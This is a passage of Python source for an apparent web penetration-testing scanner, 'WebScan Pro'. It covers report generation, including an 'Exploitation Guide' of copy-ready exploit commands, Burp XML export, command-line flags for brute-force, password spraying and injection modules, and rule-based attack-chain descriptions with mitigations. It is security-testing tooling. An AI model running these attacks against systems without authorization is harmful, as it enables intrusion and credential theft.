    chart_labels = ["Critical","High","Medium","Low","Info"]
    chart_data   = [counts.get(s,0) for s in chart_labels]
    chart_colors = ["#e74c3c","#e67e22","#f1c40f","#3498db","#95a5a6"]

    # v11.5: Split findings into Confirmed and Potential tiers
    confirmed_findings  = [f for f in all_findings if f.get("confirmed", False)]
    potential_findings  = [f for f in all_findings if not f.get("confirmed", False)]

    def _render_findings(findings_list):
        rows = ""
        for f in findings_list:
            sev = f.get("severity","Info")
            col_map = {"Critical":"#e74c3c","High":"#e67e22","Medium":"#f1c40f","Low":"#3498db","Info":"#95a5a6"}
            col = col_map.get(sev,"#95a5a6")
            title = f.get("title", f.get("url", f.get("path","Finding")))
            desc  = f.get("description","")
            rec   = f.get("recommendation","")
            evid  = f.get("evidence","")
            owasp = f.get("_owasp","")
            owasp_name = f.get("_owasp_name","")
            cwe   = f.get("_cwe","")
            cvss  = f.get("_cvss",0.0)
            biz   = f.get("_biz","")
            label = f.get("_label","")
            icon  = f.get("_icon","🔍")
            is_confirmed = f.get("confirmed", False)
            conf_badge = '<span class="conf-badge confirmed">✅ CONFIRMED</span>' if is_confirmed else '<span class="conf-badge potential">⚠️ POTENTIAL</span>'
            rows += f"""
        <div class="finding" style="border-left:4px solid {col}">
          <div class="finding-header">
            <span class="badge" style="background:{col}">{sev}</span>
            {conf_badge}
            <span class="finding-title">{icon} [{label}] {title}</span>
          </div>
          <table class="meta-table">
            {'<tr><th>OWASP</th><td>' + owasp + ' — ' + owasp_name + '</td></tr>' if owasp else ''}
            {'<tr><th>CWE</th><td>' + cwe + '</td></tr>' if cwe else ''}
            {'<tr><th>CVSS</th><td>' + str(cvss) + '</td></tr>' if cvss else ''}
          </table>
          {'<div class="detail-block"><b>Description:</b> ' + desc + '</div>' if desc else ''}
          {'<div class="detail-block evid"><b>Evidence:</b> ' + evid + '</div>' if evid else ''}
          {'<div class="detail-block biz"><b>Business Impact:</b> ' + biz + '</div>' if biz else ''}
          {'<div class="detail-block rec"><b>Recommendation:</b> ' + rec + '</div>' if rec else ''}
          """ + ("""<div class="detail-block reproduce"><b>🔁 Reproduce (copy &amp; paste):</b>""" +
              (f"""<div class="payload-line"><span class="pl">Payload used:</span> <code>{f.get('payload','')}</code></div>""" if f.get('payload') else "") +
              (f"""<pre class="curl-block">{f.get('curl_cmd','')}</pre>""" if f.get('curl_cmd') else "") +
              (f"""<div class="exploit-line"><span class="pl">Full exploit:</span><pre class="curl-block exploit">{f.get('exploit_cmd','')}</pre></div>""" if f.get('exploit_cmd') else "") +
              """</div>""" if (f.get('payload') or f.get('curl_cmd') or f.get('exploit_cmd')) else "") + """
        </div>"""
        return rows

    rows_html = ""
    if confirmed_findings:
        rows_html += '<div class="tier-header">✅ CONFIRMED VULNERABILITIES (' + str(len(confirmed_findings)) + ')</div>'
        rows_html += _render_findings(confirmed_findings)
    if potential_findings:
        rows_html += '<div class="tier-header pot">⚠️ POTENTIAL VULNERABILITIES (' + str(len(potential_findings)) + ') — Require Manual Verification</div>'
        rows_html += _render_findings(potential_findings)

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WebScan Pro v{VERSION} — {target}</title>
<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.0/dist/chart.umd.min.js"></script>
<style>
  :root{{--bg:#0d1117;--card:#161b22;--border:#30363d;--text:#c9d1d9;--accent:#58a6ff;--muted:#8b949e}}
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{background:var(--bg);color:var(--text);font-family:'Segoe UI',system-ui,sans-serif;padding:2rem 1rem}}
  .container{{max-width:1100px;margin:0 auto}}
  h1{{color:var(--accent);font-size:1.8rem;margin-bottom:.3rem}}
  .subtitle{{color:var(--muted);font-size:.9rem;margin-bottom:2rem}}
  .summary-grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(130px,1fr));gap:1rem;margin-bottom:2rem}}
  .stat-card{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1rem;text-align:center}}
  .stat-card .num{{font-size:2rem;font-weight:700}}
  .stat-card .lbl{{font-size:.75rem;color:var(--muted);text-transform:uppercase;letter-spacing:.05em}}
  .c-crit{{color:#e74c3c}}.c-high{{color:#e67e22}}.c-med{{color:#f1c40f}}
  .c-low{{color:#3498db}}.c-info{{color:#95a5a6}}.c-score{{color:var(--accent)}}
  .chart-wrap{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1.5rem;margin-bottom:2rem;max-width:420px}}
  .findings-title{{font-size:1.2rem;font-weight:700;margin-bottom:1rem;color:var(--accent)}}
  .finding{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1.2rem;margin-bottom:1rem}}
  .finding-header{{display:flex;align-items:center;gap:.7rem;margin-bottom:.7rem}}
  .badge{{border-radius:4px;padding:.2rem .6rem;font-size:.75rem;font-weight:700;color:#fff}}
  .finding-title{{font-weight:600;font-size:.95rem}}
  .meta-table{{width:100%;border-collapse:collapse;font-size:.8rem;margin:.5rem 0}}
  .meta-table th{{color:var(--muted);padding:.2rem .5rem;text-align:left;white-space:nowrap}}
  .meta-table td{{color:var(--text);padding:.2rem .5rem}}
  .detail-block{{font-size:.85rem;margin:.4rem 0;line-height:1.5;padding:.5rem;background:#0d1117;border-radius:4px}}
  .biz{{color:#f9ca24}}.rec{{color:#6bcb77}}
  .reproduce{{border-left:3px solid #a855f7;background:#1a0a2e}}
  .reproduce b{{color:#c084fc;display:block;margin-bottom:.4rem}}
  .payload-line,.exploit-line{{margin:.3rem 0;font-size:.82rem;color:#e2e8f0}}
  .payload-line .pl,.exploit-line .pl{{color:#94a3b8;font-size:.78rem}}
  .payload-line code{{background:#2d1b4e;color:#f0abfc;padding:.1rem .4rem;border-radius:3px;font-family:monospace;word-break:break-all}}
  .curl-block{{background:#0f0a1e;color:#86efac;font-family:monospace;font-size:.78rem;padding:.5rem .7rem;border-radius:4px;margin:.3rem 0;overflow-x:auto;white-space:pre-wrap;word-break:break-all;border:1px solid #4c1d95}}
  .curl-block.exploit{{color:#fca5a5;border-color:#7f1d1d}}
  .log-section{{background:var(--card);border:1px solid var(--border);border-radius:8px;padding:1rem;margin-top:2rem}}
  .log-section pre{{font-size:.75rem;color:var(--muted);white-space:pre-wrap;max-height:300px;overflow-y:auto}}
  footer{{text-align:center;color:var(--muted);font-size:.75rem;margin-top:2rem;padding-top:1rem;border-top:1px solid var(--border)}}
</style>
</head>
<body>
<div class="container">
  <h1>🔍 WebScan Pro v{VERSION}</h1>
  <div class="subtitle">Target: <strong>{target}</strong> &nbsp;|&nbsp; Scan Time: {ts_str} &nbsp;|&nbsp; Duration: {elapsed_str}</div>
  <div class="summary-grid">
    <div class="stat-card"><div class="num c-score">{score}</div><div class="lbl">Risk Score</div></div>
    <div class="stat-card"><div class="num">{total}</div><div class="lbl">Total Findings</div></div>
    <div class="stat-card"><div class="num c-crit">{counts.get('Critical',0)}</div><div class="lbl">Critical</div></div>
    <div class="stat-card"><div class="num c-high">{counts.get('High',0)}</div><div class="lbl">High</div></div>
    <div class="stat-card"><div class="num c-med">{counts.get('Medium',0)}</div><div class="lbl">Medium</div></div>
    <div class="stat-card"><div class="num c-low">{counts.get('Low',0)}</div><div class="lbl">Low</div></div>
    <div class="stat-card"><div class="num c-info">{counts.get('Info',0)}</div><div class="lbl">Info</div></div>
  </div>
  <div class="chart-wrap">
    <canvas id="sevChart" height="200"></canvas>
  </div>
  <div class="findings-title">Findings ({len(all_findings)} total — {len(confirmed_findings)} Confirmed, {len(potential_findings)} Potential{' — CVSS ≥ ' + str(cvss_min) if cvss_min else ''})</div>
  {rows_html if rows_html else '<div class="finding"><div class="finding-header"><span class="finding-title">No findings match the current filter.</span></div></div>'}
  <div class="log-section">
    <div class="findings-title">Scan Log</div>
    <pre>{chr(10).join(LOG[-200:])}</pre>
  </div>
  <footer>WebScan Pro v{VERSION} — For authorized security testing only. OWASP Top 10 (2021) · CVSS v3.1</footer>
</div>
<script>
const ctx = document.getElementById('sevChart').getContext('2d');
new Chart(ctx, {{
  type: 'doughnut',
  data: {{
    labels: {chart_labels},
    datasets: [{{data: {chart_data}, backgroundColor: {chart_colors}, borderWidth: 0}}]
  }},
  options: {{
    plugins: {{legend: {{labels: {{color:'#c9d1d9'}}}}}},
    cutout: '60%'
  }}
}});
</script>
</body>
</html>"""

    with open(hpath, "w", encoding="utf-8") as f:
        f.write(html)

# ═══ EXPLOITATION GUIDE — clean curl command reference ════════════
def export_exploitation_guide(target, out_dir="./reports"):
    """Generate a clean Exploitation Guide — exact curl commands that found each vulnerability.
    This report answers: 'which command found which bug?' and 'how do I reproduce it?'
    """
    os.makedirs(out_dir, exist_ok=True)
    ts   = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    path = os.path.join(out_dir, f"webscanpro_exploit_guide_{ts}.html")

    # Collect all findings that have payload or curl_cmd
    all_vuln = []
    for cat, items in FINDINGS.items():
        meta = CAT_META.get(cat, {})
        icon, label = CAT_TITLES.get(cat, ("🔍", cat.upper()))
        for item in items:
            sev = item.get("severity","Info")
            if sev not in ("Critical","High","Medium"): continue
            all_vuln.append({**item, "_cat": cat, "_icon": icon, "_label": label,
                             "_cvss": meta.get("cvss",0.0), "_owasp": meta.get("owasp","")})

    sev_order = {"Critical":0,"High":1,"Medium":2}
    all_vuln.sort(key=lambda x: sev_order.get(x.get("severity","Medium"),3))

    # Quick-reference table rows
    tbl_rows = ""
    for idx, f in enumerate(all_vuln, 1):
        sev = f.get("severity","Medium")
        col = {"Critical":"#ef4444","High":"#f97316","Medium":"#eab308"}.get(sev,"#64748b")
        title = f.get("title", f.get("url","Finding"))[:60]
        curl_cmd = f.get("curl_cmd","—")
        tbl_rows += f"""<tr>
          <td><span class="sev-pill" style="background:{col}">{sev}</span></td>
          <td>{f.get('_icon','')} {f.get('_label','')}</td>
          <td style="max-width:300px;word-break:break-all">{title}</td>
          <td><a href="#eg{idx}" style="color:#60a5fa">→ #{idx}</a></td>
        </tr>"""

    # Detail cards
    detail_html = ""
    for idx, f in enumerate(all_vuln, 1):
        sev = f.get("severity","Medium")
        col = {"Critical":"#ef4444","High":"#f97316","Medium":"#eab308"}.get(sev,"#64748b")
        title   = f.get("title", f.get("url","Finding"))
        payload = f.get("payload","")
        curl_cmd= f.get("curl_cmd","")
        exploit = f.get("exploit_cmd","")
        evid    = f.get("evidence","")
        param   = f.get("param","")
        url_used= f.get("url","")

        payload_html = f'<div class="eg-row"><span class="eg-lbl">💉 Payload Injected</span><code class="eg-payload">{payload}</code></div>' if payload else ""
        curl_html    = f'<div class="eg-row"><span class="eg-lbl">🔁 Reproduce (curl)</span><pre class="eg-cmd">{curl_cmd}</pre></div>' if curl_cmd else ""
        exploit_html = f'<div class="eg-row"><span class="eg-lbl">⚡ Full Exploit</span><pre class="eg-cmd eg-exploit">{exploit}</pre></div>' if exploit else ""
        evid_html    = f'<div class="eg-row"><span class="eg-lbl">📋 Evidence</span><div class="eg-evid">{evid[:300]}</div></div>' if evid else ""
        param_html   = f'<div class="eg-row"><span class="eg-lbl">🎯 Parameter</span><code class="eg-payload">{param}</code></div>' if param else ""
        url_html     = f'<div class="eg-row"><span class="eg-lbl">🌐 URL Tested</span><code class="eg-url">{url_used}</code></div>' if url_used else ""

        if not (payload or curl_cmd or exploit):
            # No command data — still show it with a note
            payload_html = '<div class="eg-row"><span class="eg-lbl muted">ℹ️ No specific curl command for this finding type — see HTML report for details.</span></div>'

        detail_html += f"""
<div class="eg-card" id="eg{idx}">
  <div class="eg-header" style="border-left:5px solid {col}">
    <span class="eg-num">#{idx}</span>
    <div>
      <span class="eg-title">{f.get('_icon','')} {title}</span>
      <span class="sev-pill" style="background:{col};margin-left:.5rem">{sev}</span>
      {'<span class="owasp-pill">'+f.get('_owasp','')+'</span>' if f.get('_owasp') else ''}
    </div>
  </div>
  <div class="eg-body">
    {url_html}{param_html}{payload_html}{curl_html}{exploit_html}{evid_html}
  </div>
</div>"""

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>WebScan Pro — Exploitation Guide — {target}</title>
<style>
  :root{{--bg:#060b14;--card:#0d1b2a;--border:#1e3a5f;--text:#e2e8f0;--accent:#60a5fa;--muted:#64748b}}
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{background:var(--bg);color:var(--text);font-family:'Segoe UI',system-ui,monospace;padding:2rem 1rem;line-height:1.6}}
  .wrap{{max-width:1100px;margin:0 auto}}
  .hero{{background:linear-gradient(135deg,#0f1a2e,#1a0a2e);border:1px solid #7c3aed;border-radius:12px;padding:2rem;margin-bottom:2rem}}
  .hero h1{{color:#c084fc;font-size:1.8rem;margin-bottom:.3rem;letter-spacing:-.02em}}
  .hero p{{color:#94a3b8;font-size:.9rem}}
  .hero .meta{{display:flex;gap:1rem;flex-wrap:wrap;margin-top:1rem;font-size:.8rem}}
  .hero .meta span{{background:#1e0a3e;border:1px solid #7c3aed;border-radius:5px;padding:.3rem .7rem;color:#c084fc}}
  .warn{{background:#1c0a00;border:1px solid #dc2626;color:#fca5a5;border-radius:8px;padding:1rem 1.2rem;margin-bottom:1.5rem;font-size:.88rem}}
  .section-title{{color:#94a3b8;font-size:.7rem;text-transform:uppercase;letter-spacing:.1em;margin:1.5rem 0 .6rem}}
  table{{width:100%;border-collapse:collapse;margin-bottom:2rem;font-size:.82rem}}
  th{{background:#0f172a;color:#94a3b8;text-align:left;padding:.5rem .8rem;font-weight:600;text-transform:uppercase;font-size:.7rem;letter-spacing:.05em}}
  td{{padding:.5rem .8rem;border-bottom:1px solid var(--border)}}
  tr:hover td{{background:#0f172a}}
  .sev-pill{{border-radius:4px;padding:.15rem .5rem;font-size:.7rem;font-weight:700;color:#fff;white-space:nowrap}}
  .owasp-pill{{background:#1e40af;color:#93c5fd;border-radius:4px;padding:.12rem .4rem;font-size:.7rem;font-weight:600;margin-left:.3rem}}
  .eg-card{{background:var(--card);border:1px solid var(--border);border-radius:10px;margin-bottom:1.2rem;overflow:hidden}}
  .eg-header{{display:flex;align-items:center;gap:.8rem;padding:.8rem 1rem;background:#0a1120}}
  .eg-num{{font-size:1.1rem;font-weight:900;color:#7c3aed;min-width:2.2rem}}
  .eg-title{{font-weight:700;font-size:.9rem;color:#e2e8f0}}
  .eg-body{{padding:.8rem 1rem}}
  .eg-row{{margin:.5rem 0}}
  .eg-lbl{{display:block;color:#94a3b8;font-size:.72rem;font-weight:700;text-transform:uppercase;letter-spacing:.06em;margin-bottom:.2rem}}
  .eg-lbl.muted{{color:#475569;font-weight:400;text-transform:none;font-style:italic;font-size:.82rem}}
  code.eg-payload{{background:#1e0a3e;color:#f0abfc;padding:.2rem .5rem;border-radius:4px;font-family:monospace;font-size:.82rem;word-break:break-all;display:inline-block;border:1px solid #4c1d95}}
  code.eg-url{{background:#0f172a;color:#93c5fd;padding:.2rem .5rem;border-radius:4px;font-family:monospace;font-size:.78rem;word-break:break-all;display:block;border:1px solid #1e3a5f}}
  pre.eg-cmd{{background:#020617;color:#86efac;font-family:monospace;font-size:.8rem;padding:.6rem .9rem;border-radius:6px;border:1px solid #166534;white-space:pre-wrap;word-break:break-all;overflow-x:auto;user-select:all;cursor:pointer}}
  pre.eg-cmd:hover{{border-color:#22c55e;background:#020f05}}
  pre.eg-exploit{{color:#fca5a5;border-color:#7f1d1d;background:#0c0505}}
  pre.eg-exploit:hover{{border-color:#ef4444;background:#0f0202}}
  .eg-evid{{background:#0f172a;border-left:3px solid #3b82f6;padding:.4rem .7rem;border-radius:0 4px 4px 0;font-family:monospace;font-size:.78rem;color:#93c5fd;white-space:pre-wrap;word-break:break-all;max-height:150px;overflow-y:auto}}
  .copy-hint{{font-size:.7rem;color:#475569;text-align:right;margin-top:.2rem}}
</style>
</head>
<body>
<div class="wrap">
  <div class="hero">
    <h1>⚡ Exploitation Guide</h1>
    <p>Exact commands the scanner used to discover each vulnerability — ready to copy and reproduce.</p>
    <div class="meta">
      <span>🎯 Target: {target}</span>
      <span>🕐 {ts_str}</span>
      <span>🐛 Total findings: {len(all_vuln)}</span>
    </div>
  </div>

  <div class="warn">
    ⚠️ <strong>Authorized Use Only.</strong> These commands are provided for security testing on systems you own or have written permission to test.
    Unauthorized use is illegal. Do not run these against production systems without explicit written authorization.
  </div>

  <div class="section-title">Quick Reference — All Findings</div>
  <table>
    <tr><th>Severity</th><th>Category</th><th>Finding</th><th>Link</th></tr>
    {tbl_rows if tbl_rows else '<tr><td colspan="4" style="color:#64748b;text-align:center">No Critical/High/Medium findings</td></tr>'}
  </table>

  <div class="section-title">Detailed Exploitation Commands</div>
  <p class="copy-hint">💡 Click any green command block to select all text for easy copying.</p>
  {detail_html if detail_html else '<p style="color:#64748b;text-align:center;padding:2rem">No Critical/High/Medium findings to display.</p>'}
</div>
<script>
  // Click green cmd blocks to select all text
  document.querySelectorAll('pre.eg-cmd').forEach(el => {{
    el.addEventListener('click', () => {{
      const sel = window.getSelection();
      const range = document.createRange();
      range.selectNodeContents(el);
      sel.removeAllRanges();
      sel.addRange(range);
    }});
  }});
</script>
</body>
</html>"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(html)
    good(f"Exploitation Guide saved: {path}")
    return path

# ═══ PDF EXPORT ═══════════════════════════════════════════════════
def export_pdf(html_path):
    try:
        from weasyprint import HTML
        pdf_path = html_path.replace(".html", ".pdf")
        HTML(filename=html_path).write_pdf(pdf_path)
        good(f"PDF report saved: {pdf_path}")
        return pdf_path
    except ImportError:
        warn("weasyprint not installed — skipping PDF export (pip install weasyprint)")
    except Exception as e:
        err(f"PDF export: {e}")
    return None

# ═══ BURP XML EXPORT ══════════════════════════════════════════════
def export_burp_xml(target, out_dir="./reports"):
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    xpath = os.path.join(out_dir, f"webscanpro_burp_{ts}.xml")
    lines = ['<?xml version="1.0" encoding="UTF-8"?>',
             '<issues burpVersion="2023.10" exportTime="' + ts + '">']
    for cat, items in FINDINGS.items():
        meta = CAT_META.get(cat, {})
        for item in items:
            sev  = item.get("severity","Info")
            conf = "Certain" if sev in ("Critical","High") else "Firm"
            title = item.get("title","Finding")
            desc  = item.get("description","")
            rec   = item.get("recommendation","")
            owasp = meta.get("owasp","")
            cwe   = meta.get("cwe","")
            lines += [
                "  <issue>",
                f"    <serialNumber>{abs(hash(title)) % 100000}</serialNumber>",
                f"    <type>0</type>",
                f"    <name><![CDATA[{title}]]></name>",
                f"    <host><![CDATA[{target}]]></host>",
                f"    <path><![CDATA[{item.get('path', item.get('url','/'))}]]></path>",
                f"    <location><![CDATA[{item.get('param','')}]]></location>",
                f"    <severity>{sev}</severity>",
                f"    <confidence>{conf}</confidence>",
                f"    <issueBackground><![CDATA[{desc}]]></issueBackground>",
                f"    <remediationBackground><![CDATA[{rec}]]></remediationBackground>",
                f"    <references><![CDATA[{owasp} {cwe}]]></references>",
                "  </issue>",
            ]
    lines.append("</issues>")
    with open(xpath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines))
    good(f"Burp XML saved: {xpath}")
    return xpath

# ═══ ARGUMENT PARSER ══════════════════════════════════════════════
def parse_args():
    p = argparse.ArgumentParser(
        prog="webscan_pro.py",
        description=f"WebScan Pro v{VERSION} — Professional Web Penetration Testing Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Examples:
  python3 webscan_pro.py http://target.com
  python3 webscan_pro.py http://target.com -v --pdf
  python3 webscan_pro.py http://target.com -q --cvss 7.0
  python3 webscan_pro.py http://target.com --resume scan_state.json
  python3 webscan_pro.py --compare report1.json report2.json
  python3 webscan_pro.py http://target.com --proxy http://127.0.0.1:8080
  python3 webscan_pro.py http://target.com --cookie "session=abc123"
  python3 webscan_pro.py http://target.com --only sqli,xss,nosql_inject
  python3 webscan_pro.py http://target.com --only ssl,headers,cors
  python3 webscan_pro.py http://target.com --fail-on-severity high
  python3 webscan_pro.py http://target.com --openapi https://target.com/api/openapi.json
  python3 webscan_pro.py http://target.com --openapi ./local-spec.yaml --llm-triage
  python3 webscan_pro.py http://target.com --llm-triage --llm-provider anthropic
""")
    p.add_argument("url",             nargs="?",   help="Target URL (e.g. http://target.com)")
    p.add_argument("-v","--verbose",  action="store_true", help="Verbose output — show every request")
    p.add_argument("-q","--quiet",    action="store_true", help="Quiet — only show vulnerabilities")
    p.add_argument("-y","--yes",      action="store_true", help="Skip all prompts (non-interactive)")
    p.add_argument("-w","--wordlist", default=None,        help="Custom wordlist file")
    p.add_argument("--combo",         default=None,        help="Credential combo file (user:pass per line) for login brute-force")
    p.add_argument("--fail-on-severity", default=None,        help="Exit with code 1 if finding >= this severity (critical/high/medium/low) — for CI/CD pipelines")
    p.add_argument("--spray",         default=None,        help="Single password to spray across common usernames")
    p.add_argument("-o","--output",   default=os.path.expanduser("~/webscan-reports"),
                                                           help="Report output directory (default: ~/webscan-reports)")
    p.add_argument("-t","--threads",  type=int,   default=None, help="Thread count (default: 50)")
    p.add_argument("--timeout",       type=int,   default=None, help="Request timeout seconds (default: 7)")
    p.add_argument("--proxy",         default=None,        help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    p.add_argument("-c","--cookie",    default=None,        help="Session cookies (e.g. 'session=abc; auth=1')")
    p.add_argument("-U","--username", default=None,        help="Username for auth bypass testing")
    p.add_argument("-P","--password", default=None,        help="Password for auth bypass testing")
    p.add_argument("--resume",        default=None,        help="Resume from checkpoint JSON file")
    p.add_argument("--compare",       nargs=2, metavar=("FILE1","FILE2"), help="Compare two JSON scan reports")
    p.add_argument("--cvss",          type=float, default=0.0, help="Min CVSS score filter for HTML report (default: 0.0)")
    p.add_argument("--pdf",           action="store_true", help="Force PDF generation (auto if weasyprint installed)")
    p.add_argument("--burp",          action="store_true", help="Export Burp Suite XML (auto-generated)")
    p.add_argument("--version",       action="store_true", help="Show version and exit")
    # Skip flags
    p.add_argument("--no-ports",      action="store_true", help="Skip port scanning")
    p.add_argument("--no-subs",       action="store_true", help="Skip subdomain enumeration")
    p.add_argument("--no-ssti",       action="store_true", help="Skip SSTI testing")
    p.add_argument("--no-cmdi",       action="store_true", help="Skip command injection testing")
    p.add_argument("--no-smuggling",  action="store_true", help="Skip HTTP request smuggling")
    p.add_argument("--no-idor",       action="store_true", help="Skip IDOR testing")
    p.add_argument("--no-advanced",   action="store_true", help="Skip Phase 2b+2c advanced modules (34–47)")
    # v11.0 flags
    p.add_argument("--scope",         default=None,
                   help="Only run these module keys, comma-separated (e.g. sqli,xss,jwt,dom_xss)")
    p.add_argument("--only",          default=None,
                   help=("Run ONLY these modules — comma-separated module keys (alias for --scope). "
                         "Available keys: waf, ip_info, ports, subdomains, headers, ssl, cookies, cors, "
                         "sqli, xss, lfi, ssti, cmdi, xxe, ssrf, csrf, jwt, redirect, idor, cors, "
                         "graphql, oauth2, deserialization, websocket, prototype_pollution, api_intel, "
                         "nosql_inject, sspp, oob_blind, file_upload, postmessage, acct_enum, login_brute, "
                         "osint_email, osint_dns, osint_dorks, osint_breach, osint_github, osint_js, "
                         "dom_xss, cache_poisoning, hpp, cve_mapping, cloud_bucket, s3_brute, wayback_urls, "
                         "zap_scan, msf_scan, traffic_capture, openvas_scan, nessus_scan, "
                         "http_smuggling, backup_files, email_security. "
                         "Example: --only sqli,xss,nosql_inject or --only zap_scan,openvas_scan"))
    p.add_argument("--rate",          type=float, default=0.0,
                   help="Seconds between requests — rate limit (default: 0 = unlimited)")
    # v12.0 flags
    p.add_argument("--openapi",       default=None,
                   help="OpenAPI/Swagger spec URL or file path to ingest before scanning "
                        "(e.g. https://target.com/api/openapi.json or ./spec.yaml)")
    p.add_argument("--llm-triage",    action="store_true",
                   help="Run AI LLM triage after scan to filter false positives "
                        "(requires ANTHROPIC_API_KEY, OPENAI_API_KEY, GOOGLE_API_KEY, GROQ_API_KEY, or OLLAMA_HOST)")
    p.add_argument("--llm-provider",  default=None,
                   help="Force specific LLM provider: anthropic|openai|google|groq|ollama (auto-detected by default)")
    # v13.0 — Speed mode & new features
    p.add_argument("--speed",         default="normal",
                   choices=["fast","normal","stealth","thorough"],
                   help="Scan speed mode: fast|normal|stealth|thorough (default: normal)")
    p.add_argument("--no-deep-subs",  action="store_true",
                   help="Skip Module 93 — Deep Subdomain Brute-Force")
    p.add_argument("--no-blind-sqli", action="store_true",
                   help="Skip Module 96 — Time-Based Blind SQLi")
    p.add_argument("--alert",         action="store_true",
                   help="Send Telegram/Slack alert for critical findings (requires TELEGRAM_BOT_TOKEN+TELEGRAM_CHAT_ID or SLACK_WEBHOOK_URL)")
    # v14.0 — Authenticated scanning
    p.add_argument("--login-url",   default="", metavar="URL",
                   help="Login form URL for authenticated scanning (Module 99)")
    p.add_argument("--login-user",  default="", metavar="USER",
                   help="Username for authenticated scanning")
    p.add_argument("--login-pass",  default="", metavar="PASS",
                   help="Password for authenticated scanning")
    # v14.0 — Professional features
    p.add_argument("--webhook",     default="", metavar="URL",
                   help="Webhook URL — POST JSON notification on scan complete")
    p.add_argument("--no-nuclei",   action="store_true",
                   help="Skip Nuclei scan (Module 98)")
    p.add_argument("--no-services", action="store_true",
                   help="Skip exposed services port scan (Modules 108-117)")
    p.add_argument("--history",     action="store_true",
                   help="Show past scan history from local SQLite database")
    p.add_argument("--compliance",  action="store_true",
                   help="Generate OWASP Top 10 + PCI-DSS compliance report HTML")
    # v15.0 flags
    p.add_argument("--passive",        action="store_true",
                   help="Enable passive recon mode (Module 144: URLScan, Wayback, crt.sh)")
    p.add_argument("--attack-graph",   action="store_true",
                   help="Generate AI attack path graph after scan")
    p.add_argument("--cred-stuff",     action="store_true",
                   help="Run credential stuffing simulation")
    p.add_argument("--spray-attack",   action="store_true",
                   help="Run password spraying simulation (v15.0)")
    p.add_argument("--no-websocket",   action="store_true",
                   help="Skip WebSocket security test (Module 127)")
    p.add_argument("--spray-user-list",default="",
                   help="Path to username list for password spraying")
    return p.parse_args()

# ═══ MODULE 92 — ATTACK-CHAIN CORRELATION ENGINE (v12.0) ══════════
def _rule_based_chains(findings):
    """Rule-based attack chain detection from known dangerous combinations."""
    cats = set(f.get("category","") for f in findings)
    chains = []

    rules = [
        {
            "requires": {"authn_bypass", "idor"},
            "name": "Account Takeover via Auth Bypass + IDOR",
            "steps": [
                "Exploit Authentication Bypass to gain unauthorized access",
                "Use IDOR to access other users' accounts and resources",
                "Exfiltrate or modify sensitive user data",
            ],
            "cvss": "9.1", "impact": "Full account takeover and data breach",
            "mitigation": "Fix authentication logic and implement proper authorization checks on every object reference",
        },
        {
            "requires": {"sqli", "authn_bypass"},
            "name": "Database Dump via SQLi + Auth Bypass",
            "steps": [
                "Bypass authentication using SQL injection in login form",
                "Enumerate database schema with UNION-based or error-based queries",
                "Extract all credentials, PII, and payment records",
            ],
            "cvss": "9.8", "impact": "Complete database compromise and credential theft",
            "mitigation": "Use prepared statements and implement strong authentication without SQL in auth flow",
        },
        {
            "requires": {"ssrf", "cmdi"},
            "name": "RCE via SSRF + Command Injection",
            "steps": [
                "Use SSRF to reach internal services (admin panels, metadata APIs)",
                "Retrieve cloud credentials or internal service tokens",
                "Chain with Command Injection for full Remote Code Execution",
            ],
            "cvss": "10.0", "impact": "Full server compromise and lateral movement to internal network",
            "mitigation": "Implement SSRF allowlist, sanitize all command inputs, use least-privilege service accounts",
        },
        {
            "requires": {"xss", "csrf"},
            "name": "Session Hijacking via XSS + CSRF",
            "steps": [
                "Inject persistent XSS payload via vulnerable input",
                "Steal session cookies or authentication tokens from victims",
                "Perform CSRF attack using stolen credentials to take over account",
            ],
            "cvss": "8.8", "impact": "Session hijacking and unauthorized actions on behalf of users",
            "mitigation": "Implement CSP, set HttpOnly cookies, enforce SameSite=Strict, add CSRF tokens",
        },
        {
            "requires": {"lfi", "cmdi"},
            "name": "RCE via LFI + Command Injection",
            "steps": [
                "Use LFI to read SSH private keys or configuration files",
                "Leverage exposed credentials to authenticate to services",
                "Execute commands via Command Injection for full RCE",
            ],
            "cvss": "9.9", "impact": "Full server compromise and persistent backdoor installation",
            "mitigation": "Validate all file paths strictly, disable dangerous PHP functions, restrict file read permissions",
        },
        {
            "requires": {"sqli", "xss"},
            "name": "Stored Payload Persistence via SQLi + XSS",
            "steps": [
                "Use SQL Injection to write malicious XSS payload into database",
                "Payload executes in browser of every user viewing affected page",
                "Mass session theft and credential harvesting at scale",
            ],
            "cvss": "9.0", "impact": "Mass user compromise and large-scale data exfiltration",
            "mitigation": "Use parameterized queries and encode all output with context-aware escaping",
        },
        {
            "requires": {"authn_bypass", "privesc"},
            "name": "Privilege Escalation via Auth Bypass + Admin Access",
            "steps": [
                "Bypass authentication to gain initial application access",
                "Navigate to exposed admin panel or privileged endpoint",
                "Escalate to administrative role for full application control",
            ],
            "cvss": "9.3", "impact": "Complete application takeover and admin-level access",
            "mitigation": "Enforce strict authentication, hide admin interfaces, implement role-based access control",
        },
        {
            "requires": {"http_smuggling", "xss"},
            "name": "Cache Poisoning via HTTP Smuggling + XSS",
            "steps": [
                "Use HTTP Request Smuggling to poison shared cache",
                "Inject XSS payload into cached response",
                "Every user requesting the poisoned page executes the payload",
            ],
            "cvss": "9.0", "impact": "Widespread XSS affecting all users via poisoned cache",
            "mitigation": "Fix HTTP/1.1 parsing inconsistencies, implement cache-control headers, sanitize all outputs",
        },
    ]

    for rule in rules:
        if rule["requires"].issubset(cats):
            chains.append({k: v for k, v in rule.items() if k != "requires"})

    return chains[:5]  # max 5 rule-based chains


def _llm_attack_chains(findings, ak, ok, gk):
